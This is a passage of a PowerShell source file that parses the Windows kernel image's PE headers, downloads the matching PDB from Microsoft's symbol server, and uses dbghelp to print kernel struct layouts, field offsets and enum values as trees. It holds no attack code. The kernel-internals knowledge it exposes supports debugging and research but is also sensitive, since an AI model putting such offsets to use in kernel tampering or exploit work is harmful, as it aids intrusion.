            $pdbAge  = [uint32][Marshal]::ReadInt32($pRsds, 20)

            $pdbName = Split-Path ([Marshal]::PtrToStringAnsi([IntPtr]($pRsds.ToInt64() + 24))) -Leaf
            break
        }

        if (-not $pdbName) { throw "RSDS CodeView record not found in debug directory." }

    } finally {
        $pinned.Free()
    }

    # -- Phase 2: Download PDB if missing --
    $destination = Join-Path $DownloadFolder "$pdbName\$pdbGuid$pdbAge\$pdbName"
    if (-not (Test-Path $destination)) {
        if (!$NoLog.IsPresent) {
          Write-Warning "PDB missing locally. Downloading..."
        }
        New-Item -ItemType Directory -Path (Split-Path $destination) -Force | Out-Null
        $url = "https://msdl.microsoft.com/download/symbols/$pdbName/$pdbGuid$pdbAge/$pdbName"
        Invoke-WebRequest -Uri $url -OutFile $destination -UserAgent "Microsoft-Symbol-Server/10.0.0.0"
    }

    # -- Phase 3: Resolve struct / type info via dbghelp --
    $hPseudo = [IntPtr]::new(0xDEAD0000 + (Get-Random -Max 0xFFFF))

    $SIZEOF_SYMBOL_INFO = 88
    $MAX_SYM_NAME       = 2000
    $BufferSize          = $SIZEOF_SYMBOL_INFO + ($MAX_SYM_NAME * 2)

    $PdbDir = Split-Path $destination
    [void]$KHNtApi::SymInitialize($hPseudo, $PdbDir, $false)

    try {
        $modBase = $KHNtApi::SymLoadModuleEx(
            $hPseudo, [IntPtr]::Zero, $destination, $null,
            $ImageBase, $SizeOfImage, [IntPtr]::Zero, [uint32]0
        )
        if ($modBase -eq 0) { throw "Failed to load module in dbghelp." }

        # -- IMAGEHLP_SYMBOL_TYPE_INFO enum --
        $TI_GET_SYMTAG        = [uint32]0
        $TI_GET_SYMNAME       = [uint32]1
        $TI_GET_LENGTH        = [uint32]2
        $TI_GET_TYPE          = [uint32]3
        $TI_GET_BASETYPE      = [uint32]5
        $TI_FINDCHILDREN      = [uint32]7
        $TI_GET_OFFSET        = [uint32]10
        $TI_GET_COUNT         = [uint32]12
        $TI_GET_CHILDRENCOUNT = [uint32]13
        $TI_GET_BITPOSITION   = [uint32]14
        $TI_GET_LEXICALPARENT = [uint32]21
        $TI_GET_UDTKIND       = [uint32]24
        $TI_GET_NESTED        = [uint32]19

        # -- SymTag constants --
        $SymTagData         = 7
        $SymTagUDT          = 11
        $SymTagEnum         = 12
        $SymTagFunctionType = 13
        $SymTagPointerType  = 14
        $SymTagArrayType    = 15
        $SymTagBaseType     = 16
        $SymTagTypedef      = 17

        # -- BasicType -> friendly name --
        $script:btMap = @{
            0  = 'NoType'
            1  = 'VOID'
            2  = 'CHAR'
            3  = 'WCHAR'
            6  = 'INT'
            7  = 'UINT'
            8  = 'FLOAT'
            10 = 'BOOL'
            13 = 'LONG'
            14 = 'ULONG'
            25 = 'CURRENCY'
            31 = 'HRESULT'
        }

        # -- Helper: read a DWORD via SymGetTypeInfo --
        function Get-TypeInfoDword {
            param([uint64]$mod, [uint32]$typeId, [uint32]$what)
            $p = [Marshal]::AllocHGlobal(4)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $what, $p)) {
                    return [uint32][Marshal]::ReadInt32($p)
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        # -- Helper: read a ULONG64 via SymGetTypeInfo --
        function Get-TypeInfoQword {
            param([uint64]$mod, [uint32]$typeId, [uint32]$what)
            $p = [Marshal]::AllocHGlobal(8)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $what, $p)) {
                    return [uint64][BitConverter]::ToUInt64([BitConverter]::GetBytes([Marshal]::ReadInt64($p)), 0)
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        # -- Helper: read a type name (WCHAR*) via TI_GET_SYMNAME --
        function Get-TypeInfoName {
            param([uint64]$mod, [uint32]$typeId)
            $pp = [Marshal]::AllocHGlobal([IntPtr]::Size)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $TI_GET_SYMNAME, $pp)) {
                    $namePtr = [Marshal]::ReadIntPtr($pp)
                    $name    = [Marshal]::PtrToStringUni($namePtr)
                    [Marshal]::FreeHGlobal($namePtr)   # LocalFree via HGlobal
                    return $name
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($pp) }
        }

        # -- Helper: resolve type-index -> human-readable type string --
        function Resolve-TypeName {
            param([uint64]$mod, [uint32]$typeId, [int]$depth = 0)
            if ($depth -gt 10) { return "..." }

            $tag = Get-TypeInfoDword $mod $typeId $TI_GET_SYMTAG
            if ($null -eq $tag) { return "?" }

            switch ([int]$tag) {

                # -- Base type (CHAR, INT, ULONG, VOID, ...) --
                $SymTagBaseType {
                    $bt  = Get-TypeInfoDword $mod $typeId $TI_GET_BASETYPE
                    $len = Get-TypeInfoQword $mod $typeId $TI_GET_LENGTH
                    $n   = if ($script:btMap.ContainsKey([int]$bt)) { $script:btMap[[int]$bt] } else { "bt$bt" }
                    if ($null -ne $len) { return "$n ($($len)B)" }
                    return $n
                }

                # -- Pointer --
                $SymTagPointerType {
                    $inner = Get-TypeInfoDword $mod $typeId $TI_GET_TYPE
                    if ($null -ne $inner) {
                        $innerName = Resolve-TypeName $mod $inner ($depth + 1)
                        return "PTR -> $innerName"
                    }
                    return "PTR"
                }

                # -- Array --
                $SymTagArrayType {
                    $inner = Get-TypeInfoDword $mod $typeId $TI_GET_TYPE
                    $count = Get-TypeInfoDword $mod $typeId $TI_GET_COUNT
                    $innerName = if ($null -ne $inner) { Resolve-TypeName $mod $inner ($depth + 1) } else { "?" }
                    return "$innerName[$count]"
                }

                $SymTagEnum {
                    $name = Get-TypeInfoName $mod $typeId
                    #Write-Host "ENUM FOUND: TypeId=$typeId Name=$name"
                    if ($name) { return "ENUM -> $name" }
                    return "ENUM"
                }

                # -- UDT / Struct --
                $SymTagUDT {
                    $name = Get-TypeInfoName $mod $typeId

                    if ($name) { return $name }
                    return "UDT"
                }

                # -- Typedef: resolve underlying type --
                $SymTagTypedef {
                    $inner = Get-TypeInfoDword $mod $typeId $TI_GET_TYPE

                    if ($null -ne $inner) {
                        return Resolve-TypeName $mod $inner ($depth + 1)
                    }

                    $name = Get-TypeInfoName $mod $typeId
                    if ($name) { return $name }

                    return "TYPEDEF"
                }

                # -- Function type --
                $SymTagFunctionType { return "FUNCTION" }

                # -- Fallback --
                default { return "Tag$tag" }
            }
        }

        # -- Allocate SYMBOL_INFO buffer --
        $pSymbolInfo = Set-IntPtr -Size $BufferSize -InitialValue $SIZEOF_SYMBOL_INFO
        [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)   # MaxNameLen at offset 0x50

        $results = @()

        foreach ($name in $TypeName) {

            # Try the name as given, then with/without '_' prefix
            $tryNames = @($name)
            if ($name.StartsWith('_')) {
                $tryNames += $name.Substring(1)
            } else {
                $tryNames += "_$name"
            }

            $found = $false

            foreach ($tryName in $tryNames) {
                # Reset SYMBOL_INFO header for each attempt
                [Marshal]::WriteInt32($pSymbolInfo, 0, $SIZEOF_SYMBOL_INFO)
                [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)

                if (-not $KHNtApi::SymGetTypeFromName($hPseudo, $modBase, $tryName, $pSymbolInfo)) {
                    continue
                }

                $found = $true
                $typeIndex = [uint32][Marshal]::ReadInt32($pSymbolInfo, 4)   # TypeIndex at offset 4

                # Struct total size
                $structSize = Get-TypeInfoQword $modBase $typeIndex $TI_GET_LENGTH

                # Children count
                $childCount = Get-TypeInfoDword $modBase $typeIndex $TI_GET_CHILDRENCOUNT
                if ($null -eq $childCount) { $childCount = 0 }

                # -- Enumerate children via TI_FINDCHILDREN_PARAMS --
                #   struct { ULONG Count; ULONG Start; ULONG ChildId[Count]; }
                $fcSize = 8 + (4 * [Math]::Max($childCount, 1))
                $pFC    = [Marshal]::AllocHGlobal($fcSize)
                [Marshal]::WriteInt32($pFC, 0, $childCount)   # Count
                [Marshal]::WriteInt32($pFC, 4, 0)             # Start

                $fields = [System.Collections.Generic.List[PSCustomObject]]::new()

                try {
                    if ($childCount -gt 0 -and
                        $KHNtApi::SymGetTypeInfo($hPseudo, $modBase, $typeIndex, $TI_FINDCHILDREN, $pFC)) {

                        for ($ci = 0; $ci -lt $childCount; $ci++) {
                            $childId = [uint32][Marshal]::ReadInt32($pFC, 8 + ($ci * 4))

                            # Field name
                            $fieldName = Get-TypeInfoName $modBase $childId
                            if (-not $fieldName) { $fieldName = "field_$ci" }

                            # Offset inside the struct
                            $offset = Get-TypeInfoDword $modBase $childId $TI_GET_OFFSET

                            # Bit position (for bitfields; $null when not a bitfield)
                            $bitPos = Get-TypeInfoDword $modBase $childId $TI_GET_BITPOSITION

                            # Field's type index -> resolve name and size
                            $fieldTypeIdx = Get-TypeInfoDword $modBase $childId $TI_GET_TYPE
                            $typeName  = "?"
                            $fieldSize = $null

                            if ($null -ne $fieldTypeIdx) {
                                $typeName  = [string](Resolve-TypeName $modBase $fieldTypeIdx 0)
                                $fieldSize = Get-TypeInfoQword $modBase $fieldTypeIdx $TI_GET_LENGTH
                            }

                            $field = [PSCustomObject]@{
                                Name   = [string]$fieldName
                                Offset = [string]$(if ($null -ne $offset) { "0x$($offset.ToString('X'))" } else { "?" })
                                RVA    = [Int32]$offset
                                Size   = $fieldSize
                                Type   = [string]$typeName
                                BitPos = $(if ($null -ne $bitPos) { $bitPos } else { $null })
                            }

                            $fields.Add($field)
                        }
                    }
                } finally {
                    [Marshal]::FreeHGlobal($pFC)
                }
                if (!$NoLog.IsPresent) {
                  # Print struct header as info
                  Write-Host ""
                  Write-Host "  $tryName   Size: 0x$($structSize.ToString('X')) ($structSize bytes)   Fields: $childCount" -ForegroundColor Cyan
                  Write-Host ""
                }

                $results += $fields

                break   # found -- stop trying variants
            }

            if (-not $found) {
                if (!$NoLog.IsPresent) {
                  Write-Warning "Type not found: $name  (tried: $($tryNames -join ', '))"
                }
            }
        }

        Release-IntPtr -handle $pSymbolInfo -Method HGlobal

    } finally {
        [void]$KHNtApi::SymCleanup($hPseudo)
    }

    # -- Return fields directly --
    return $results
}
function Resolve-StructTree {
    <#
    .SYNOPSIS
        BFS struct dump: flat main list, then sub-structs expanded in sections
        sorted by field count (most important first).
    .PARAMETER TypeName
        Root struct type name (with or without leading underscore).
    .PARAMETER MaxDepth
        How many levels of sub-struct sections to expand. Default: 5.
    .PARAMETER StopTypes
        Types to treat as leaves (not expanded into their own section).
    .EXAMPLE
        Show-StructTree -TypeName 'KPCR' -MaxDepth 5
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [string]$TypeName,
        [string]$FilePath = 'C:\windows\system32\ntoskrnl.exe',
        [int]$MaxDepth = 5,
        [string[]]$StopTypes = @(
            'POP_IRP_DATA',
            'PO_DEVICE_NOTIFY',
            'PO_IRP_MANAGER',
            'PO_DIRECTED_DRIPS_STATE',
            'IOP_IRP_STACK_PROFILER',
            'PENDING_RELATIONS_LIST_ENTRY',
            'PNP_REBALANCE_TRACE_CONTEXT'
        )
    )

    # Box-drawing (PS 5.1 safe)
    $BRANCH = [string][char]0x251C + [string][char]0x2500 + [string][char]0x2500 + ' '
    $LAST   = [string][char]0x2514 + [string][char]0x2500 + [string][char]0x2500 + ' '
    $HLINE  = [string][char]0x2500

    # State
    $infoCache = @{}
    $enumCache = @{}

    $expanded = [System.Collections.Generic.HashSet[string]]::new(
        [System.StringComparer]::OrdinalIgnoreCase
    )
    $stopSet   = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($st in $StopTypes) { [void]$stopSet.Add($st.TrimStart('_')) }
    $stats = @{ Types = 0; Fields = 0; Sections = 0; Skipped = 0 }

    # --- Helpers ---
    function Get-CachedInfo ([string]$clean) {
        if (-not $infoCache.ContainsKey($clean)) {
            $infoCache[$clean] = @(Resolve-StructInfo -BinaryPath $FilePath -TypeName $clean -NoLog 6>$null)
        }
        return $infoCache[$clean]
    }

    function Get-CachedEnum ([string]$clean) {
        if (-not $enumCache.ContainsKey($clean)) {
            $enumCache[$clean] = @(
                Resolve-EnumInfo `
                    -BinaryPath $FilePath `
                    -TypeName $clean `
                    -NoLog
            )
        }

        return $enumCache[$clean]
    }

    function Test-Scalar ([string]$name) {
        if ($stopSet.Contains($name)) { return $true }
        $name -match '^(U?INT\d*|U?LONG\d*|U?SHORT|U?CHAR|VOID|BOOL(EAN)?|BYTE|W?CHAR|WORD|DWORD|QWORD|SIZE_T|PVOID|HANDLE|NTSTATUS|HRESULT|KIRQL|KPRIORITY|CCHAR|KAFFINITY|KPROCESSOR_MODE|U?LARGE_INTEGER|SINGLE|DOUBLE|GUID|UNICODE_STRING|STRING|ANSI_STRING|EX_PUSH_LOCK|SLIST_HEADER|GROUP_AFFINITY|M128A|XSAVE_AREA_HEADER|CLIENT_ID|KAPC_STATE|RTL_RB_TREE|RTL_BALANCED_NODE|KDPC|KWAIT_STATUS_REGISTER|KLOCK_ENTRY|KSCB|COUNTER_READING)\b'
    }

    # Extract child type name from a Type string
    function Get-ChildName ([string]$typeStr) {
        if ($typeStr -match '(?:PTR\s*->\s*)?_([A-Za-z0-9_]+)') { return $Matches[1] }
        return $null
    }

    # Format offset - handle '0x180', integer, '?', or junk
    function Fmt-Off ($off) {
        if ($null -eq $off) { return '0x???' }
        if ($off -is [string]) {
            if ($off.StartsWith('0x')) { return $off }
            $parsed = 0
            if ([int]::TryParse($off, [ref]$parsed)) { return '0x' + $parsed.ToString('X') }
            return "0x($off)"
        }
        try { return '0x' + ([int]$off).ToString('X') } catch { return '0x???' }
    }

    # --- Print one section: flat field list for a type ---
    # Returns list of child struct names that need their own sections
    function Print-Section ([string]$clean) {
        $fields = @(Get-CachedInfo $clean)
        if ($fields.Count -eq 0) { return @() }

        [void]$expanded.Add($clean)
        $stats.Types++
        $stats.Fields += $fields.Count

        # Collect children that are struct types (non-scalar, non-expanded)
        $pendingChildren = [System.Collections.Generic.List[object]]::new()

        for ($i = 0; $i -lt $fields.Count; $i++) {
            $f = $fields[$i]
            if (-not $f) { continue }
            $isLast = ($i -eq $fields.Count - 1)
            $connector = if ($isLast) { $LAST } else { $BRANCH }

            $offStr  = Fmt-Off $f.Offset
            $namePad = $f.Name.PadRight(32)
            $sizePad = "[$($f.Size)]".PadRight(8)

            # Determine tag for this field
            $tag = ''
            $isEnum = $false
            $enumMembers = @()

            if ($f.Type -match '^ENUM\s*->\s*(.+)$') {
                $isEnum = $true
                $enumName = $Matches[1].Trim()
                $enumMembers = @(Get-CachedEnum $enumName)

                if ($enumMembers.Count -gt 0) {
                    $tag = "  ($($enumMembers.Count) enum values)"
                }
            }

            # Expand struct children only, not enums
            if (-not $isEnum) {
                $childName = Get-ChildName $f.Type

                if ($childName -and -not (Test-Scalar $childName)) {
                    $childFields = @(Get-CachedInfo $childName)

                    if ($childFields.Count -gt 0) {
                        if ($expanded.Contains($childName)) {
                            $tag = "  >> see above"
                        } else {
                            $tag = "  ($($childFields.Count) fields)"

                            [void]$pendingChildren.Add([PSCustomObject]@{
                                Name       = $childName
                                FieldCount = $childFields.Count
                            })
                        }
                    }
                }
            }

            # Print the field itself
            Write-Host "  ${connector}${offStr}`t${namePad}${sizePad}$($f.Type)${tag}"

            # Print enum members beneath their owning field
            if ($isEnum) {
                foreach ($member in $enumMembers) {
                    Write-Host "      $($member.Name) = $($member.Value) [$($member.Hex)]" -ForegroundColor DarkCyan
                }
            }
        }

        # Return unique children sorted by field count descending
        $seen = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        $unique = @()
        foreach ($c in $pendingChildren) {
            if (-not $expanded.Contains($c.Name) -and $seen.Add($c.Name)) {
                $unique += $c
            }
        }
        return @($unique | Sort-Object -Property FieldCount -Descending)
    }

    # === Main: BFS expansion ===
    $root = $TypeName.TrimStart('_')
    $rootFields = @(Get-CachedInfo $root)

    # Header
    Write-Host ''
    Write-Host "  Struct Tree: _${root}  (BFS, MaxDepth ${MaxDepth})" -ForegroundColor Cyan
    Write-Host "  $($HLINE * 60)" -ForegroundColor DarkGray

    # Level 0: root section
    Write-Host ''
    Write-Host "  _${root}  ($($rootFields.Count) fields)" -ForegroundColor Yellow
    Write-Host ''
    $stats.Sections++
    $queue = @(Print-Section $root)

    # BFS: expand queued children level by level
    $depth = 1
    while ($queue.Count -gt 0 -and $depth -lt $MaxDepth) {
        $nextQueue = @()
        foreach ($item in $queue) {
            if ($expanded.Contains($item.Name)) { continue }

            $fields = @(Get-CachedInfo $item.Name)
            if ($fields.Count -eq 0) { continue }

            # Section header
            Write-Host ''
            Write-Host "  $($HLINE * 3) _$($item.Name)  ($($item.FieldCount) fields) $($HLINE * 3)" -ForegroundColor Yellow
            Write-Host ''
            $stats.Sections++

            $children = @(Print-Section $item.Name)
            $nextQueue += $children
        }
        $queue = $nextQueue
        $depth++
    }

    # Count anything left unexpanded
    if ($queue.Count -gt 0) {
        $stats.Skipped = $queue.Count
    }

    # Summary
    Write-Host ''
    Write-Host "  $($HLINE * 60)" -ForegroundColor DarkGray
    $parts = @(
        "$($stats.Sections) sections"
        "$($stats.Types) types"
        "$($stats.Fields) fields"
    )
    if ($stats.Skipped -gt 0) { $parts += "$($stats.Skipped) not expanded (depth limit)" }
    if ($StopTypes.Count -gt 0) { $parts += "$($StopTypes.Count) stop-types" }
    Write-Host "  $($parts -join '  |  ')" -ForegroundColor DarkGray
    Write-Host ''
}
function Format-StructLayout {
    <#
    .SYNOPSIS
        Self-contained, single-session, multi-wave struct tree dumper.
        Merges PE/PDB parsing, dbghelp resolution, and wave engine into one function.

    .DESCRIPTION
        Model:
        - Root struct -> parse fields -> expand unique sub-structs inline
        - Shared sub-structs (referenced >1 AND >= MinSharedFields) -> promote to next wave
        - Helper types (HelperTypes list OR shared with < MinSharedFields fields) ->
          never inline, never mid-wave; collected and parsed in a final helper wave
        - Each struct parsed exactly once (inline OR wave root, never both)
        - Cycles -> ">> see above"
        - Repeat waves until queue empty, then one helper wave at the end

    .PARAMETER MinSharedFields
        Minimum field count for a shared type to be promoted as a wave root.
        Shared types below this threshold are treated as helpers (deferred to end).
        Default: 8

    .PARAMETER HelperTypes
        Pre-filter list of known helper/utility struct names.
        These are ALWAYS deferred to the final helper wave, regardless of
        reference count or field count. They never expand inline and never
        appear in regular waves. Matched case-insensitively, with or without
        leading underscore.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [string]$TypeName,

        [string]$FilePath       = 'C:\windows\system32\ntoskrnl.exe',
        [string]$DownloadFolder = 'C:\Symbols',
        [int]$MaxDepth          = 0,
        [int]$ScanDepth         = 0,
        [int]$MinSharedFields   = 8,

        [string[]]$HelperTypes  = @(
            'LIST_ENTRY',
            'SINGLE_LIST_ENTRY',
            'SLIST_ENTRY',
            'UNICODE_STRING',
            'ANSI_STRING',
            'STRING',
            'LARGE_INTEGER',
            'ULARGE_INTEGER',
            'LUID',
            'GUID',
            'EX_PUSH_LOCK',
            'EX_FAST_REF',
            'EX_RUNDOWN_REF',
            'RTL_AVL_TREE',
            'RTL_RB_TREE',
            'RTL_BALANCED_NODE',
            'RTL_DYNAMIC_HASH_TABLE',
            'KEVENT',
            'KMUTANT',
            'KSEMAPHORE',
            'KDPC',
            'KTIMER',
            'KGATE',
            'KGUARDED_MUTEX',
            'FAST_MUTEX',
            'KLOCK_QUEUE_HANDLE',
            'OWNER_ENTRY',
            'ERESOURCE',
            'WNF_STATE_NAME',
            'PS_PROTECTION',
            'SE_AUDIT_PROCESS_CREATION_INFO',
            'JOBOBJECT_WAKE_FILTER',
            'PROCESS_DISK_COUNTERS',
            'PROCESS_ENERGY_VALUES',
            'MMSUPPORT_FLAGS',
            'MMSUPPORT_INSTANCE',
            'MMSUPPORT_SHARED',
            'MMSUPPORT_FULL',
            'ALPC_PROCESS_CONTEXT',
            'CLIENT_ID'
        ),

        [string[]]$StopTypes    = @(
            'POP_IRP_DATA',
            'PO_DEVICE_NOTIFY',
            'PO_IRP_MANAGER',
            'PO_DIRECTED_DRIPS_STATE',
            'IOP_IRP_STACK_PROFILER',
            'PENDING_RELATIONS_LIST_ENTRY',
            'PNP_REBALANCE_TRACE_CONTEXT'
        )
    )

    $effectiveMaxDepth  = if ($MaxDepth  -le 0) { [int]::MaxValue } else { $MaxDepth }
    $effectiveScanDepth = if ($ScanDepth -le 0) { [int]::MaxValue } else { $ScanDepth }
    $depthLabel         = if ($MaxDepth  -le 0) { 'UNLIMITED' }     else { "$MaxDepth" }
    $scanLabel          = if ($ScanDepth -le 0) { 'UNLIMITED' }     else { "$ScanDepth" }

    # -- Box-drawing characters --
    $VLINE       = [string][char]0x2502
    $BRANCH      = [string][char]0x251C + [string][char]0x2500 + [string][char]0x2500 + ' '
    $LAST        = [string][char]0x2514 + [string][char]0x2500 + [string][char]0x2500 + ' '
    $HLINE       = [string][char]0x2500
    $PARSED_SUB  = [string][char]0x251C + ([string][char]0x2500 * 8) + ' > '
    $PARSED_ROOT = ([string][char]0x2500 * 8) + ' > '

    # -- Caches & tracking sets --
    $infoCache   = [System.Collections.Generic.Dictionary[string, object[]]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $enumCache   = [System.Collections.Generic.Dictionary[string, object[]]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $parsedTypes = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $originMeta  = @{}

    $seenShared  = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $expanded    = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $visiting    = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $promoted    = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)

    # -- Stop set (never expand at all) --
    $stopSet = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($st in $StopTypes) {
        if (-not [string]::IsNullOrWhiteSpace($st)) { [void]$stopSet.Add($st.TrimStart('_')) }
    }

    # -- Helper set (always deferred to final wave) --
    $helperSet = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($ht in $HelperTypes) {
        if (-not [string]::IsNullOrWhiteSpace($ht)) { [void]$helperSet.Add($ht.TrimStart('_')) }
    }
    # Queue to collect helpers as we encounter them
    $helperQueue = [System.Collections.Generic.Dictionary[string, object]]::new([System.StringComparer]::OrdinalIgnoreCase)

    $stats = @{
        Waves          = 0;  Sections       = 0;  Types         = 0
        Fields         = 0;  Deferred       = 0;  DepthDeferred = 0
        ParsedOnce     = 0;  CacheHits      = 0;  InlineCount   = 0
        HelperDeferred = 0
    }

    # ===============================================================
    #  PHASE 1 - Parse PE headers (extract PDB signature)
    # ===============================================================
    $bytes  = [System.IO.File]::ReadAllBytes($FilePath)
    $pinned = [GCHandle]::Alloc($bytes, [GCHandleType]::Pinned)

    try {
        $pBase = $pinned.AddrOfPinnedObject()
        $DOS   = [Marshal]::PtrToStructure($pBase, [Type][PE+_IMAGE_DOS_HEADER])
        $NT    = [Marshal]::PtrToStructure(
            [IntPtr]($pBase.ToInt64() + $DOS.e_lfanew),
            [Type][PE+_IMAGE_NT_HEADERS64]
        )

        $ImageBase    = $NT.OptionalHeader.ImageBase
        $SizeOfImage  = $NT.OptionalHeader.SizeOfImage
        $debugDirRVA  = $NT.OptionalHeader.DataDirectory[6].VirtualAddress
        $debugDirSize = $NT.OptionalHeader.DataDirectory[6].Size
        if ($debugDirRVA -eq 0) { throw 'No debug directory in PE.' }

        $secBase  = $pBase.ToInt64() + $DOS.e_lfanew + [Marshal]::SizeOf([Type][PE+_IMAGE_NT_HEADERS64])
        $secSize  = [Marshal]::SizeOf([Type][PE+_IMAGE_SECTION_HEADER])
        $Sections = @(0..($NT.FileHeader.NumberOfSections - 1) | ForEach-Object {
            [Marshal]::PtrToStructure([IntPtr]($secBase + ($_ * $secSize)), [Type][PE+_IMAGE_SECTION_HEADER])
        })

        $RvaToOffset = {
            param([uint32]$Rva)
            foreach ($s in $Sections) {
                if ($Rva -ge $s.VirtualAddress -and $Rva -lt ($s.VirtualAddress + $s.SizeOfRawData)) {
                    return $Rva - $s.VirtualAddress + $s.PointerToRawData
                }
            }
            throw "RVA 0x$($Rva.ToString('X')) not in any section."
        }

        $debugDirFileOffset = & $RvaToOffset $debugDirRVA
        $pdbName = $null; $pdbGuid = $null; $pdbAge = 0
        $dbgEntrySize = [Marshal]::SizeOf([Type][PE+_IMAGE_DEBUG_DIRECTORY])
        $numEntries   = [int]($debugDirSize / $dbgEntrySize)

        for ($i = 0; $i -lt $numEntries; $i++) {
            $dbg = [Marshal]::PtrToStructure(
                [IntPtr]($pBase.ToInt64() + $debugDirFileOffset + ($i * $dbgEntrySize)),
                [Type][PE+_IMAGE_DEBUG_DIRECTORY]
            )
            if ($dbg.Type -ne 2) { continue }
            $pRsds = [IntPtr]($pBase.ToInt64() + $dbg.PointerToRawData)
            if ([Marshal]::PtrToStringAnsi($pRsds, 4) -ne 'RSDS') { continue }

            $guidBytes = [byte[]]::new(16)
            [Marshal]::Copy([IntPtr]($pRsds.ToInt64() + 4), $guidBytes, 0, 16)
            $pdbGuid = (New-Object Guid (, $guidBytes)).ToString('N').ToUpper()
            $pdbAge  = [uint32][Marshal]::ReadInt32($pRsds, 20)
            $pdbName = Split-Path ([Marshal]::PtrToStringAnsi([IntPtr]($pRsds.ToInt64() + 24))) -Leaf
            break
        }
        if (-not $pdbName) { throw 'RSDS CodeView record not found.' }
    } finally {
        $pinned.Free()
    }

    # ===============================================================
    #  PHASE 2 - Download PDB if missing
    # ===============================================================
    $destination = Join-Path $DownloadFolder "$pdbName\$pdbGuid$pdbAge\$pdbName"
    if (-not (Test-Path $destination)) {
        Write-Warning 'PDB missing locally. Downloading...'
        New-Item -ItemType Directory -Path (Split-Path $destination) -Force | Out-Null
        $url = "https://msdl.microsoft.com/download/symbols/$pdbName/$pdbGuid$pdbAge/$pdbName"
        Invoke-WebRequest -Uri $url -OutFile $destination -UserAgent 'Microsoft-Symbol-Server/10.0.0.0'
    }

    # ===============================================================
    #  PHASE 3 - Open ONE dbghelp session for the entire run
    # ===============================================================
    $hPseudo = [IntPtr]::new(0xDEAD0000 + (Get-Random -Max 0xFFFF))
    $SIZEOF_SYMBOL_INFO = 88
    $MAX_SYM_NAME       = 2000
    $BufferSize         = $SIZEOF_SYMBOL_INFO + ($MAX_SYM_NAME * 2)
    $pSymbolInfo        = $null

    $PdbDir = Split-Path $destination
    [void]$KHNtApi::SymInitialize($hPseudo, $PdbDir, $false)

    try {
        $modBase = $KHNtApi::SymLoadModuleEx(
            $hPseudo, [IntPtr]::Zero, $destination, $null,
            $ImageBase, $SizeOfImage, [IntPtr]::Zero, [uint32]0
        )
        if ($modBase -eq 0) { throw 'Failed to load module in dbghelp.' }

        # -- dbghelp constants --
        $TI_GET_SYMTAG        = [uint32]0
        $TI_GET_SYMNAME       = [uint32]1
        $TI_GET_LENGTH        = [uint32]2
        $TI_GET_TYPE          = [uint32]3
        $TI_GET_BASETYPE      = [uint32]5
        $TI_FINDCHILDREN      = [uint32]7
        $TI_GET_OFFSET        = [uint32]10
        $TI_GET_VALUE         = [uint32]11
        $TI_GET_COUNT         = [uint32]12
        $TI_GET_CHILDRENCOUNT = [uint32]13
        $TI_GET_BITPOSITION   = [uint32]14

        $SymTagUDT          = 11
        $SymTagEnum         = 12
        $SymTagFunctionType = 13
        $SymTagPointerType  = 14
        $SymTagArrayType    = 15
        $SymTagBaseType     = 16
        $SymTagTypedef      = 17

        $script:btMap = @{
            0='NoType'; 1='VOID'; 2='CHAR'; 3='WCHAR'; 6='INT'; 7='UINT'
            8='FLOAT'; 10='BOOL'; 13='LONG'; 14='ULONG'; 25='CURRENCY'; 31='HRESULT'
        }

        # Allocate reusable SYMBOL_INFO buffer
        $pSymbolInfo = Set-IntPtr -Size $BufferSize -InitialValue $SIZEOF_SYMBOL_INFO
        [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)

    #region -- dbghelp low-level helpers ------------------------------

        function Get-TypeInfoDword ([uint64]$mod, [uint32]$typeId, [uint32]$what) {
            $p = [Marshal]::AllocHGlobal(4)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $what, $p)) {
                    return [uint32][Marshal]::ReadInt32($p)
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        function Get-TypeInfoQword ([uint64]$mod, [uint32]$typeId, [uint32]$what) {
            $p = [Marshal]::AllocHGlobal(8)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $what, $p)) {
                    return [uint64][BitConverter]::ToUInt64(
                        [BitConverter]::GetBytes([Marshal]::ReadInt64($p)), 0)
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        function Get-TypeInfoName ([uint64]$mod, [uint32]$typeId) {
            $pp = [Marshal]::AllocHGlobal([IntPtr]::Size)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $TI_GET_SYMNAME, $pp)) {
                    $namePtr = [Marshal]::ReadIntPtr($pp)
                    $name    = [Marshal]::PtrToStringUni($namePtr)
                    [Marshal]::FreeHGlobal($namePtr)
                    return $name
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($pp) }
        }

        function Get-TypeInfoEnumValue ([uint64]$mod, [uint32]$typeId) {
            $p = [Marshal]::AllocHGlobal(24)
            try {
                [Marshal]::Copy(([byte[]]::new(24)), 0, $p, 24)
